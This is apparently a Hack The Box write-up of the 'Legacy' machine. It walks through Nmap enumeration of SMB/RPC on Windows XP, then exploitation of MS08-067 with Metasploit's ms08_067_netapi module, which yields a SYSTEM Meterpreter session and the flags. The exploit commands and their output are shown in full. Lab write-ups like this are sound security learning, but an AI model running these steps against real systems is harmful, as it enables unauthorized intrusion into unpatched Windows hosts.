## 1. Initial Enumeration

I wanted to keep the reconnaissance and exploitation workflow organized inside Metasploit, so I first initialized its database and launched the console:

```bash
sudo msfdb init
sudo msfconsole
```

Once Metasploit started, I created a dedicated workspace for Legacy:

```text
workspace -a legacy
```

A separate workspace keeps the scan results and discovered hosts associated with this machine rather than mixing them with other assessments.

I checked that the database connection was active and launched a full TCP port scan using `db_nmap`:

```text
db_status
db_nmap <TARGET_IP> -p- --min-rate 5000
```

The scan identified three open TCP ports:

```text
PORT    STATE SERVICE
135/tcp open  msrpc
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

All three services are associated with Windows networking. Ports `139` and `445` indicated that SMB was exposed, while port `135` is used by Microsoft RPC. This made Windows RPC and SMB vulnerabilities the natural areas to investigate next.

## 2. Service and Operating System Detection

To get more detail about the exposed services and operating system, I ran service-version detection and the default NSE scripts against the three open ports:

```text
db_nmap <TARGET_IP> -p135,139,445 -sV -sC
```

![NMAP Enumeration](Images/Image1.png)

The SMB scripts provided additional host information:

```text
smb-security-mode:
  account_used: guest
  authentication_level: user
  challenge_response: supported
  message_signing: disabled (dangerous, but default)

smb-os-discovery:
  OS: Windows XP (Windows 2000 LAN Manager)
  Computer name: legacy
  NetBIOS computer name: LEGACY
  Workgroup: HTB
```

The key finding was the operating-system identification: **Windows XP**. With RPC and SMB exposed, I started researching vulnerabilities affecting this platform and its network services.

## 3. Identifying MS08-067 (CVE-2008-4250)

One of the first relevant vulnerabilities I came across was **CVE-2008-4250**, tracked by Microsoft as **MS08-067** and addressed by security update **KB958644**.

MS08-067 is a remote code execution vulnerability in the Windows Server service. It can be triggered by specially crafted RPC requests, making the exposed RPC/SMB-related services relevant to the investigation.

The Windows XP identification, combined with the exposed RPC and SMB services, made this vulnerability a promising candidate to test. The version and operating-system information provided a lead, but the successful exploit would be the evidence that the target was vulnerable.

I searched the Metasploit Framework for the corresponding module:

```text
search MS08-067
```

The search returned:

```text
exploit/windows/smb/ms08_067_netapi
```

I selected it:

```text
use exploit/windows/smb/ms08_067_netapi
```

Before running the module, I inspected its configuration:

```text
show options
```

![Metasploit module configuration](Images/Image2.png)

For this target, I configured the remote host and local callback interface:

```text
set RHOSTS <TARGET_IP>
set LHOST tun0
```

`RHOSTS` identifies the target machine. `LHOST` specifies the local interface that the reverse connection should use. In this lab, `tun0` is the VPN interface used to communicate with the Hack The Box network.

With the required options configured, I launched the exploit:

```text
run
```

The module successfully established a Meterpreter session on the target.

## 4. Confirming the Access Level

After receiving the Meterpreter session, I checked which account it was running under:

```text
getuid
```

The result was:

```text
Server username: NT AUTHORITY\\SYSTEM
```

This confirmed that the exploit had provided SYSTEM-level access.

I then opened a standard Windows command shell from Meterpreter:

```text
shell
```

The target identified itself as Windows XP:

```text
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.
```

As an additional check, I tried running:

```cmd
whoami
```

However, the command was not available on this older Windows installation:

```text
'whoami' is not recognized as an internal or external command,
operable program or batch file.
```

Rather than treating that as a problem with the session, I used the `%USERPROFILE%` environment variable to inspect the profile associated with the current process:

```cmd
echo %USERPROFILE%
```

The output was:

```text
C:\WINDOWS\system32\config\systemprofile
```

This path is consistent with the SYSTEM account's profile. Combined with Meterpreter's explicit `getuid` result, it confirmed that the session was operating with SYSTEM privileges.

![Access Check](Images/Image3.png)

Because the exploit had already provided the highest local privilege level, there was no need for a separate privilege-escalation stage.

## 5. Locating and Retrieving the Flags

With SYSTEM-level access confirmed, I searched the filesystem for the standard HTB flag filenames.

To locate the user flag:

```cmd
dir "\user.txt" /s /b
```

The result was:

```text
C:\Documents and Settings\john\Desktop\user.txt
```

I repeated the search for the root flag:

```cmd
dir "\root.txt" /s /b
```

This returned:

```text
C:\Documents and Settings\Administrator\Desktop\root.txt
```

Finally, I used the Windows `type` command to read both files:

```cmd
type "C:\Documents and Settings\john\Desktop\user.txt"
type "C:\Documents and Settings\Administrator\Desktop\root.txt"
```

Both flags were successfully retrieved.

![User and Root flags](Images/Image4.png)

---

## Attack Path Summary

1. Initialized Metasploit and created a dedicated `legacy` workspace.
2. Scanned all TCP ports and identified RPC, NetBIOS, and SMB.
3. Used service detection and SMB scripts to identify the target as Windows XP.
4. Researched the exposed RPC/SMB services and identified MS08-067 (CVE-2008-4250) as a promising vulnerability.
5. Selected Metasploit's `exploit/windows/smb/ms08_067_netapi` module.
6. Configured `RHOSTS` and `LHOST`, then successfully obtained a Meterpreter session.
7. Used `getuid` to confirm that the session was running as `NT AUTHORITY\\SYSTEM`.
8. Located and read both flags from the Windows filesystem.

## Additional Enumeration Note: MS17-010

During enumeration, I also identified that the machine was vulnerable to **MS17-010 (EternalBlue)**. I decided not to use that route for this walkthrough because I already have a separate write-up demonstrating exploitation of this vulnerability. Instead, I focused on MS08-067 to document a different route to compromising Legacy.

This is worth noting because it records another viable attack path without duplicating the exploitation steps covered in my MS17-010 write-up.

## Key Takeaways

- **Use service enumeration to guide vulnerability research.** Identifying Windows XP alongside exposed RPC and SMB services provided a focused direction for further investigation.
- **Treat operating-system fingerprints as leads.** The scan suggested a platform that could be affected by MS08-067, while the successful exploit confirmed that the vulnerability was present in this target.
- **Use the right privilege-checking method for the environment.** The older Windows installation did not include `whoami`, but Meterpreter's `getuid` command provided a direct identity check.
- **A foothold can already be fully privileged.** The exploit returned a SYSTEM-level session, so no additional local privilege escalation was needed.
